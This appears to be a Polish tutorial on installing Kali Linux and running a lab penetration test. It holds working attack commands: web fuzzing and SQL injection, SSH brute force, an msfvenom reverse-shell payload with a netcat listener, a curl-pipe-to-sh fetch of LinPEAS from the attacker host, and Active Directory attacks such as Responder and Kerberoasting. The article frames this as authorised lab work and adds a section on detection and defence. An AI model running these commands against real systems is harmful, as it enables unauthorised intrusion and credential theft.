---
title: "Kali Linux: czym jest, jak pobrać, zainstalować i używać"
description: "Kali Linux: którą wersję pobrać, jak zainstalować ją na PC, VirtualBox, VMware i USB oraz podstawowe polecenia do testów, od skanowania po Active Directory."
image: /kali-linux-distribuzione-pentest-ethical-hacking.webp
draft: false
date: 2027-01-01
categories:
  - guides-resources
subcategories:
  - concetti
tags:
  - Kali Linux
  - Penetration Testing
  - Ethical Hacking
  - Offensive Security
  - Security Tools
slug: kali-linux
keyword: kali linux
ai_label: translated
---
Kali Linux to darmowa dystrybucja Linuksa oparta na Debianie, rozwijana przez Offensive Security do testów penetracyjnych, analizy forensic i nauki bezpieczeństwa. Najprościej zacząć od gotowej maszyny wirtualnej: pobierasz ją, otwierasz w VirtualBox albo VMware i logujesz się jako `kali` / `kali`. Na pulpit wystarczy 2 GB RAM, ale jeśli używasz Burp Suite, weź lepiej 8. Polecenia poniżej dotyczą Kali 2026.4, najnowszej wersji na 31 grudnia 2026.

## Kali Linux: czym jest i do czego służy

Kali zbiera w jednym systemie setki gotowych, skonfigurowanych narzędzi do bezpieczeństwa. Powstała w 2013 roku po BackTracku, a utrzymuje ją ta sama organizacja, która wydaje certyfikaty OSCP, OSEP i OSWE. Najczęstsze zastosowania:

- testy penetracyjne sieci, aplikacji webowych i systemów, za zgodą właściciela;
- ocena podatności, czyli znajdowanie i klasyfikowanie słabych punktów;
- **analiza forensic i reverse engineering** dysków, pamięci i programów;
- **CTF i nauka** na platformach takich jak HackTheBox i TryHackMe.

Kali nie jest pomyślana jako system na co dzień, a twórcy odradzają ją osobom, które nie znają Linuksa. Możesz zacząć mimo to, jeśli użyjesz jej w maszynie wirtualnej i najpierw nauczysz się podstawowych poleceń Linuksa.

Trzy rzeczy do zapamiętania od razu:

- **Instalowanie i używanie jest legalne.** Atakowanie cudzych systemów bez zgody jest przestępstwem: w Polsce obowiązuje art. 267 Kodeksu karnego.
- **Nie czyni cię anonimowym**: nie ukrywa adresu IP.
- **Nie czyni cię hakerem**: dobór narzędzia i zrozumienie wyniku to nadal twoja robota.

> Używaj tych narzędzi tylko na własnych systemach, w laboratorium albo za pisemną zgodą.

## Kali Linux download: którą wersję pobrać

Pobieraj Kali wyłącznie z [oficjalnej strony](https://www.kali.org/get-kali/). Na początek wybierz **Virtual Machines**; jeśli chcesz zainstalować system na dysku, pobierz Kali Linux ISO w wersji **Installer**.

| Gdzie chcesz używać | Co pobrać | Na co zwrócić uwagę |
| --- | --- | --- |
| VirtualBox, VMware, Hyper-V | Virtual Machines | Dobry wybór na start |
| Dysk komputera | ISO Installer 64-bit | Potrzeba 20 GB; partycjonowanie z przewodnikiem kasuje cały dysk |
| Pendrive USB | ISO Live Boot | Po restarcie zmiany przepadają, jeśli nie przygotujesz trwałości (persistence) |
| Windows bez VirtualBox | Kali dla WSL | Bez ataków na sieci Wi-Fi |
| Mac z czipem Apple | ISO Installer ARM64 | Działa w maszynie wirtualnej, np. w UTM |
| Raspberry Pi | Obraz ARM dla twojego modelu | Trzeba go zapisać na karcie microSD o pojemności co najmniej 16 GB |
| Telefon z Androidem | Kali NetHunter | Funkcje zależą od roota |

Zanim zaczniesz, sprawdź, czy ISO jest nienaruszone. W Linuksie i macOS:

```bash
shasum -a 256 kali-linux-2026.4-installer-amd64.iso
```

W Windows:

```cmd
certutil -hashfile kali-linux-2026.4-installer-amd64.iso sha256
```

Wynik musi być identyczny z sumą kontrolną podaną na stronie. Jeśli zmieni się choć jeden znak, pobierz plik ponownie. Żeby mieć pewność, że lista sum pochodzi naprawdę od Kali, sprawdź jej podpis: z już zaimportowanym oficjalnym kluczem `gpg --verify SHA256SUMS.gpg SHA256SUMS` musi odpowiedzieć „Good signature”.

## Jak zainstalować Kali Linux

### VirtualBox i VMware: gotowa maszyna

1. Rozpakuj pobrane archiwum programem 7-Zip.
2. W VirtualBox kliknij **Dodaj** i wybierz plik `.vbox`. W VMware kliknij **Open a Virtual Machine** i wybierz plik `.vmx`.
3. Przydziel co najmniej 2 GB RAM.
4. Uruchom i zaloguj się jako użytkownik `kali`, hasło `kali`.
5. Zrób snapshot: jeśli coś zepsujesz, cofniesz się w minutę.

Jeśli maszyna się nie uruchamia, włącz wirtualizację (Intel VT-x lub AMD-V) w BIOS-ie; jeśli ekran sprawia kłopoty, wyłącz przyspieszenie 3D.

Do testów Wi-Fi w maszynie wirtualnej potrzebujesz adaptera USB, który obsługuje tryb monitor i wstrzykiwanie pakietów.

### Kali Linux live: wersja przenośna na USB

Potrzebny jest pendrive o pojemności co najmniej 8 GB, który zostanie wyczyszczony. Otwórz Etchera, wybierz ISO Live przyciskiem **Flash from file**, wskaż pendrive przyciskiem **Select target** i kliknij **Flash!**. Potem zrestartuj komputer i wybierz pendrive w menu startowym. Jeśli komputer go odrzuca, wyłącz Secure Boot w ustawieniach firmware'u.

Żeby zachować pliki i ustawienia, potrzebna jest osobna partycja trwałości; przy starcie wybierz **Live USB Persistence**.

### Kali Linux na Windows przez WSL

Otwórz PowerShell jako administrator:

```powershell
wsl --install --distribution kali-linux
```

Zrestartuj komputer: przy pierwszym uruchomieniu Kali każe ci utworzyć użytkownika i hasło. System jest minimalny, więc narzędzia dodajesz później, przez metapakiety. Zacznij od terminala; jeśli chcesz też pulpit, na WSL 2 jest Win-KeX:

```bash
sudo apt update
sudo apt install -y kali-win-kex
kex --win -s
```

### Kali Linux w Dockerze

Jeśli masz już Dockera, jedno polecenie otwiera terminal Kali w kilka sekund:

```bash
docker run --tty --interactive kalilinux/kali-rolling
```

Obraz jest prawie pusty: w kontenerze doinstaluj narzędzia, których potrzebujesz, na przykład `apt update && apt -y install kali-linux-headless`. Nadaje się do szybkiego testu w terminalu. Do pulpitu, Wi-Fi czy pełnego laboratorium lepsza jest maszyna wirtualna.

### Instalacja na dysku i dual boot z Windows

Najpierw zapisz pliki gdzie indziej: błąd na partycjach może skasować wszystko. Żeby zostawić też Windows, wyłącz szybkie uruchamianie, zwolnij co najmniej 20 GB i w Installerze wybierz opcję partycjonowania z przewodnikiem, która używa największego ciągłego wolnego obszaru. Secure Boot trzeba wyłączyć, bo jądro Kali nie jest podpisane. Gdy pojawi się pytanie o GRUB, wskaż dysk sam: bez tego kroku Kali nie wystartuje.

### Kali Linux po polsku: zmiana języka i klawiatury

Nie ma osobnego ISO w języku polskim, więc w Installerze wybierz język na pierwszym ekranie. W maszynie gotowej klawiatura jest amerykańska, a zmienia się ją tak:

```bash
sudo dpkg-reconfigure keyboard-configuration
sudo dpkg-reconfigure locales
```

W drugim menu wybierz `pl_PL.UTF-8`, potem uruchom ponownie.

### Mac i MacBook Pro

Z czipem Apple utwórz maszynę wirtualną w UTM, wybierz **Virtualize** i użyj ISO Installer ARM64. Z procesorem Intel potrzebny jest natomiast obraz 64-bit dla PC.

### Kali Linux Android: NetHunter na smartfonie

| Edycja | Czego potrzebujesz | Co dostajesz |
| --- | --- | --- |
| Rootless | Bez roota | Terminal, pakiety Kali i pulpit |
| Lite | Telefon z rootem | Dodatkowo aplikacje NetHunter i Metasploit z bazą danych |
| Pełna | Root i jądro dla twojego modelu | Dodatkowo wstrzykiwanie Wi-Fi i ataki HID, w których telefon udaje klawiaturę |

Zacznij od Rootless: działa bez roota i nie powoduje utraty gwarancji. Kroki są w [dokumentacji NetHunter](https://www.kali.org/docs/nethunter/). Root natomiast osłabia zabezpieczenia i może unieważnić gwarancję.

## Jak używać Kali Linux: pierwsze kroki

### Hasło domyślne i aktualizacja Kali Linux

Hasło `kali` jest publiczne: zmień je od razu, potem zaktualizuj system.

```bash
passwd
sudo apt update && sudo apt -y full-upgrade
```

Powtarzaj aktualizację regularnie, ale nie w trakcie trwającego testu. Żeby sprawdzić, jaką masz wersję:

```bash
grep VERSION /etc/os-release
```

Wersja 2026.4 ukazała się 24 grudnia 2026 z jądrem 7.2 i pięcioma nowymi narzędziami. Jeśli już masz Kali, nie potrzebujesz nowego ISO: wystarczy polecenie aktualizacji.

### Instalacja brakujących narzędzi

Metapakiet instaluje całą grupę narzędzi. W WSL zacznij od tego domyślnego:

```bash
sudo apt install -y kali-linux-default
```

Dla jednej kategorii użyj `kali-tools-web`, `kali-tools-passwords`, `kali-tools-wireless` albo `kali-tools-forensics`. Unikaj `kali-linux-everything`: zajmuje dużo miejsca i spowalnia każdą aktualizację.

## Narzędzia Kali Linux: którego użyć w każdym etapie

Zacznij od pytania, nie od narzędzia. Kolejność idzie za etapami ataku z modelu Cyber Kill Chain.

- **Co jest wystawione?** [Nmap](/pl/artykuly/nmap/) znajduje hosty i porty; [Shodan](/pl/artykuly/shodan/) pokazuje to, co już widać w Internecie.
- **Czy są znane podatności?** OpenVAS i [Nessus](/pl/artykuly/nessus/) szukają ich automatycznymi skanami; wyniki trzeba potem zweryfikować. Nessus nie jest w repozytoriach Kali: pobiera się go ze strony Tenable.
- **Czy aplikacja webowa jest bezpieczna?** [Burp Suite](/pl/artykuly/burp-suite/) służy do badania i modyfikowania żądań, SQLmap do sprawdzania SQL injection.
- **Czy hasła wytrzymują?** [Hashcat](/pl/artykuly/hashcat/) i John the Ripper pracują na hashach, Hydra sprawdza logowania do usług sieciowych.
- **Czy podatność da się wykorzystać?** Metasploit Framework zbiera exploity i payloady.
- **Co przechodzi przez sieć?** [Wireshark](/pl/artykuly/wireshark/) analizuje ruch; Bettercap i Ettercap symulują atak man-in-the-middle w laboratorium.
- **Jak daleko można zajść po uzyskaniu dostępu?** Impacket działa na protokołach Windows; NetExec, następca CrackMapExec, sprawdza poświadczenia i uprawnienia na wielu hostach naraz; Ligolo-ng i ProxyChains docierają do sieci wewnętrznych.
- **Co się stało na maszynie?** Autopsy analizuje dyski, Volatility 3 pamięć.
- **Co robi plik binarny?** Ghidra i GDB służą do reverse engineeringu.

## Polecenia Kali Linux: test penetracyjny krok po kroku

Tutaj masz pełny łańcuch, od pierwszego kontaktu aż po sieć wewnętrzną. `192.0.2.10` to cel, a `192.0.2.50` to twoja maszyna z Kali: wpisz własne adresy. Do laboratorium nadają się maszyny celowo podatne, w sieci **Host-only** VirtualBoxa, do której nikt z zewnątrz nie ma dostępu.

![Od skanowania do domeny](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDQ5MSIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7c2VxdWVuY2UmcXVvdDssIFsmcXVvdDtLYWxpIHwgTWFzenluYSBkb2NlbG93YSB8IEtvbnRyb2xlciBkb21lbnkmcXVvdDssICZxdW90OzEgJmd0OyAyIHwgU2thbm93YW5pZSBwb3J0w7N3IGkgdXPFgnVnJnF1b3Q7LCAmcXVvdDsxICZndDsgMiB8IEV4cGxvaXQgbHViIHpuYWxlemlvbmUgaGFzxYJvJnF1b3Q7LCAmcXVvdDsyICZndDsgMSB8IFJldmVyc2Ugc2hlbGwmcXVvdDssICZxdW90OzEgJmd0OyAzIHwgxbvEhWRhbmllIGJpbGV0w7N3JnF1b3Q7LCAmcXVvdDszICZndDsgMSB8IEhhc2ggZG8gc3ByYXdkemVuaWEgdyBIYXNoY2F0JnF1b3Q7XV0iPgogIDxkZWZzPgogICAgPG1hcmtlciBpZD0iYXJyb3ciIHZpZXdCb3g9IjAgMCAxMCAxMCIgcmVmWD0iOSIgcmVmWT0iNSIgbWFya2VyV2lkdGg9IjgiIG1hcmtlckhlaWdodD0iOCIgb3JpZW50PSJhdXRvLXN0YXJ0LXJldmVyc2UiPgogICAgICA8cGF0aCBkPSJNMCwwIEwxMCw1IEwwLDEwIHoiIGZpbGw9IiNmZmZmZmYiLz4KICAgIDwvbWFya2VyPgogICAgPG1hcmtlciBpZD0iYXJyb3dSZWQiIHZpZXdCb3g9IjAgMCAxMCAxMCIgcmVmWD0iOSIgcmVmWT0iNSIgbWFya2VyV2lkdGg9IjgiIG1hcmtlckhlaWdodD0iOCIgb3JpZW50PSJhdXRvLXN0YXJ0LXJldmVyc2UiPgogICAgICA8cGF0aCBkPSJNMCwwIEwxMCw1IEwwLDEwIHoiIGZpbGw9IiNmZjAxMDMiLz4KICAgIDwvbWFya2VyPgogIDwvZGVmcz4KICA8cmVjdCB3aWR0aD0iNTYwIiBoZWlnaHQ9IjQ5MSIgZmlsbD0iIzZiMDAwMSIvPgogIDxsaW5lIHgxPSIxMDEuMzMzIiB5MT0iMTAwIiB4Mj0iMTAxLjMzMyIgeTI9IjQ3OSIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjEiIHN0cm9rZS1kYXNoYXJyYXk9IjYsNCIvPgogIDxsaW5lIHgxPSIyODAiIHkxPSIxMDAiIHgyPSIyODAiIHkyPSI0NzkiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIxIiBzdHJva2UtZGFzaGFycmF5PSI2LDQiLz4KICA8bGluZSB4MT0iNDU4LjY2NyIgeTE9IjEwMCIgeDI9IjQ1OC42NjciIHkyPSI0NzkiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIxIiBzdHJva2UtZGFzaGFycmF5PSI2LDQiLz4KICA8cmVjdCB4PSI0MC4zNzk5IiB5PSIxMTQiIHdpZHRoPSIzMDAuNTc0IiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjE5MC42NjciIHk9IjEzNiIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+MS4gU2thbm93YW5pZSBwb3J0w7N3IGkgdXPFgnVnPC90ZXh0PgogIDxsaW5lIHgxPSIxMDEuMzMzIiB5MT0iMTYzIiB4Mj0iMjc2IiB5Mj0iMTYzIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIzNy40OTA5IiB5PSIxODciIHdpZHRoPSIzMDYuMzUyIiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjE5MC42NjciIHk9IjIwOSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+Mi4gRXhwbG9pdCBsdWIgem5hbGV6aW9uZSBoYXPFgm88L3RleHQ+CiAgPGxpbmUgeDE9IjEwMS4zMzMiIHkxPSIyMzYiIHgyPSIyNzYiIHkyPSIyMzYiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjEwMy4zNiIgeT0iMjYwIiB3aWR0aD0iMTc0LjYxMyIgaGVpZ2h0PSIzNSIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIxOTAuNjY3IiB5PSIyODIiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjMuIFJldmVyc2Ugc2hlbGw8L3RleHQ+CiAgPGxpbmUgeDE9IjI4MCIgeTE9IjMwOSIgeDI9IjEwNS4zMzMiIHkyPSIzMDkiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjE4NC4wMjYiIHk9IjMzMyIgd2lkdGg9IjE5MS45NDciIGhlaWdodD0iMzUiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMjgwIiB5PSIzNTUiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjQuIMW7xIVkYW5pZSBiaWxldMOzdzwvdGV4dD4KICA8bGluZSB4MT0iMTAxLjMzMyIgeTE9IjM4MiIgeDI9IjQ1NC42NjciIHkyPSIzODIiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjEwNi42MDEiIHk9IjQwNiIgd2lkdGg9IjM0Ni43OTgiIGhlaWdodD0iMzUiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMjgwIiB5PSI0MjgiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjUuIEhhc2ggZG8gc3ByYXdkemVuaWEgdyBIYXNoY2F0PC90ZXh0PgogIDxsaW5lIHgxPSI0NTguNjY3IiB5MT0iNDU1IiB4Mj0iMTA1LjMzMyIgeTI9IjQ1NSIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iMjAiIHk9IjI0IiB3aWR0aD0iMTYyLjY2NyIgaGVpZ2h0PSI3NiIgcng9IjgiIGZpbGw9IiMwMDAwMDAiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIyIi8+CiAgPHRleHQgeD0iMTAxLjMzMyIgeT0iNjkiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjAiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZmZmZmYiPkthbGk8L3RleHQ+CiAgPHJlY3QgeD0iMTk4LjY2NyIgeT0iMjQiIHdpZHRoPSIxNjIuNjY3IiBoZWlnaHQ9Ijc2IiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSIyODAiIHk9IjU2LjUiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjAiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZmZmZmYiPk1hc3p5bmE8L3RleHQ+CiAgPHRleHQgeD0iMjgwIiB5PSI4MS41IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjIwIiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmZmZmZmIj5kb2NlbG93YTwvdGV4dD4KICA8cmVjdCB4PSIzNzcuMzMzIiB5PSIyNCIgd2lkdGg9IjE2Mi42NjciIGhlaWdodD0iNzYiIHJ4PSI4IiBmaWxsPSIjMDAwMDAwIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMiIvPgogIDx0ZXh0IHg9IjQ1OC42NjciIHk9IjU2LjUiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjAiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZmZmZmYiPktvbnRyb2xlcjwvdGV4dD4KICA8dGV4dCB4PSI0NTguNjY3IiB5PSI4MS41IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjIwIiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmZmZmZmIj5kb21lbnk8L3RleHQ+Cjwvc3ZnPgo=)

### Skanowanie: znajdowanie maszyn, portów i usług

```bash
# Maszyny włączone w sieci
sudo nmap -sn 192.0.2.0/24
# Wszystkie porty TCP, potem szczegóły tylko otwartych
sudo nmap -p- -oA ports 192.0.2.10
sudo nmap -sC -sV -p 21,80,445 -oA services 192.0.2.10
# Exploity publiczne dla znalezionej wersji
searchsploit "vsftpd 2.3.4"
```

`-sV` rozpoznaje program i wersję, `-sC` uruchamia podstawowe skrypty, `-oA` zapisuje wszystko do pliku. Wynik searchsploit to hipoteza: dystrybucja mogła już załatać lukę bez zmiany numeru wersji. Pozostałe opcje opisuje poradnik o [Nmapie](/pl/artykuly/nmap/).

### Atak na stronę internetową

Najpierw szukaj ukrytych stron, potem testuj parametry. Listy słów są w `/usr/share/seclists`, po `sudo apt install seclists`.

```bash
# Ukryte strony i katalogi
ffuf -u http://192.0.2.10/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt -e .php,.bak -fc 404
# Niebezpieczne pliki i słabe konfiguracje
nikto -host http://192.0.2.10
# SQL injection: lista baz danych, z żądania zapisanego w Burp Suite
sqlmap -r request.txt --batch --dbs
```

Plik `.bak` to często kopia pliku PHP z hasłem do bazy danych w środku. Ręczne próby robisz w [Burp Suite](/pl/artykuly/burp-suite/); resztę znajdziesz w przewodniku po SQLmap.

### Atak na hasła

```bash
# Listę rockyou trzeba rozpakować tylko raz
sudo gunzip /usr/share/wordlists/rockyou.txt.gz
# Próby logowania przez SSH, po cztery naraz, stop przy pierwszym poprawnym haśle
hydra -l admin -P /usr/share/wordlists/rockyou.txt -t 4 -f ssh://192.0.2.10
# Hashe już pobrane: wyszukiwanie odbywa się na twoim komputerze
john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
john --show hashes.txt
```

Hydra robi hałas i może zablokować konta: najpierw sprawdź limit prób. John i [Hashcat](/pl/artykuly/hashcat/) natomiast pracują na twoim komputerze i cel tego nie zauważa.

### Exploit i reverse shell

**Reverse shell** to terminal celu, który łączy się z tobą. Przygotowujesz plik, nasłuchujesz i uruchamiasz go na maszynie laboratoryjnej.

```bash
# Plik dla Linuksa łączący się z twoją maszyną z Kali na porcie 4444
msfvenom -p linux/x64/shell_reverse_tcp LHOST=192.0.2.50 LPORT=4444 -f elf -o shell.elf
# Nasłuch na twojej Kali
nc -lvnp 4444
# Bieżący katalog dostępny przez web, do pobrania pliku z celu
python3 -m http.server 8000
```

Jeśli znaleziona wersja ma gotowy moduł, Metasploit zrobi to sam: `msfconsole -q`, potem `search`, `use`, `set RHOSTS` i `run`.

### Privilege escalation: od użytkownika do roota

Po wejściu prawie zawsze jesteś zwykłym użytkownikiem. Te polecenia, uruchomione na celu, szukają drogi do roota:

```bash
# Kim jesteś i co możesz uruchomić jako root
id
sudo -l
# Programy uruchamiane z uprawnieniami właściciela
find / -perm -4000 -type f 2>/dev/null
# Kontrola automatyczna: LinPEAS, pobrany z twojej maszyny z Kali
curl http://192.0.2.50:8000/linpeas.sh | sh
```

LinPEAS instaluje się poleceniem `sudo apt install peass` i leży w `/usr/share/peass/linpeas`: uruchom serwer webowy z tego katalogu. Na czerwono i żółto zaznacza najbardziej prawdopodobne ścieżki.

### Windows i Active Directory

```bash
# Przechwytywanie hashy NetNTLMv2 w sieci
sudo responder -I eth0 -v
# Udostępnione katalogi czytelne dla znalezionego użytkownika
nxc smb 192.0.2.0/24 -u user -p 'Password1' --shares
# Kerberoasting: bilety usług, potem do złamania w Hashcacie
impacket-GetUserSPNs lab.local/user:'Password1' -dc-ip 192.0.2.20 -request
# Mapa ścieżek do Domain Admin
bloodhound-python -d lab.local -u user -p 'Password1' -ns 192.0.2.20 -c All --zip
# Zdalny terminal, jeśli użytkownik może używać WinRM
evil-winrm -i 192.0.2.10 -u user -p 'Password1'
```

Kolejność jest taka jak w prawdziwym ataku: najpierw zwykły użytkownik, potem usługi ze słabymi hasłami, na końcu droga do administratora domeny. Każdy krok ma swój przewodnik: Responder, Impacket i NetExec, następca CrackMapExec.

Jeśli z przejętej maszyny widać inną sieć, Ligolo-ng albo ProxyChains przeprowadzą cię do środka. Na koniec zapisz polecenie, godzinę i wynik: bez tego raportu nie napiszesz.

## Jak wykrywać ataki z Kali i się przed nimi bronić

Samej Kali nie da się zablokować: można rozpoznać to, co robią jej narzędzia, które działają też gdzie indziej.

| Atak | Co widać w logach | Pierwsza obrona |
| --- | --- | --- |
| Skanowanie | Jedno źródło dotyka wielu portów lub hostów | Ograniczyć wystawione usługi i aktualizować resztę |
| Brute force | Dużo nieudanych logowań, potem jedno udane | Uwierzytelnianie wieloskładnikowe i limit prób |
| Atak na web | Seria nietypowych parametrów i błędów | Poprawić aplikację i filtrować żądania |
| Man-in-the-middle | Adres MAC bramy się zmienia | Dynamic ARP Inspection na przełącznikach |
| Przejęcie hashy NTLM | Nieoczekiwane odpowiedzi LLMNR i NBT-NS | Wyłączyć oba protokoły, nadużywane przez Responder |

Zbieraj logi w jednym miejscu i sprawdzaj alerty autoryzowanym skanem: jeśli nic nie zadziała, regułę trzeba poprawić. Żeby ćwiczyć po stronie obrony, jest **Kali Purple**, osobne ISO z narzędziami takimi jak Suricata, Zeek i Elastic Security.

Chroń też swoją maszynę z Kali, bo zawiera poświadczenia i raporty. To polecenie pokazuje nasłuchujące porty i programy, które je otworzyły:

```bash
sudo ss -tulpn
```

## Często zadawane pytania o Kali Linux

### Czy mogę używać Kali Linux jako głównego systemu?

Możesz, ale lepiej tego nie robić: jest stworzona do testów, a nie do codziennej pracy. Zostaw swój system i otwieraj Kali w maszynie wirtualnej.

### Co lepsze: Kali Linux, Parrot OS czy Ubuntu?

Kali, jeśli przygotowujesz się do certyfikatów Offensive Security albo robisz testy penetracyjne. Parrot OS ma podobne narzędzia i lepiej nadaje się do ogólnego użytku. Ubuntu sprawdzi się do nauki Linuksa.

### Czy 4 GB RAM w komputerze wystarczą?

Do Live z USB tak. Do maszyny wirtualnej to za mało, bo maszyna dzieli tę pamięć z systemem hosta.

### Dlaczego hakerzy lubią Kali Linux?

Bo daje im gotowe narzędzia w jednym miejscu i jest bardzo popularna w testach penetracyjnych oraz szkoleniach. Nie jest jednak obowiązkowa: te same narzędzia działają też na innych dystrybucjach.

### Czy muszę umieć programować?

Na początek nie: najpierw trzeba znać terminal i sieci. Bash i Python przydają się, gdy chcesz zautomatyzować sprawdzenie albo zrozumieć exploit.

## Źródła

- [Kali Linux: oficjalne obrazy, instalacja i wymagania](https://www.kali.org/get-kali/)
- [Kali Linux: informacje o wydaniu, dla kogo, użytkownicy i metapakiety](https://www.kali.org/docs/introduction/should-i-use-kali-linux/)
- [Kali NetHunter: edycje dla Androida](https://www.kali.org/docs/nethunter/)
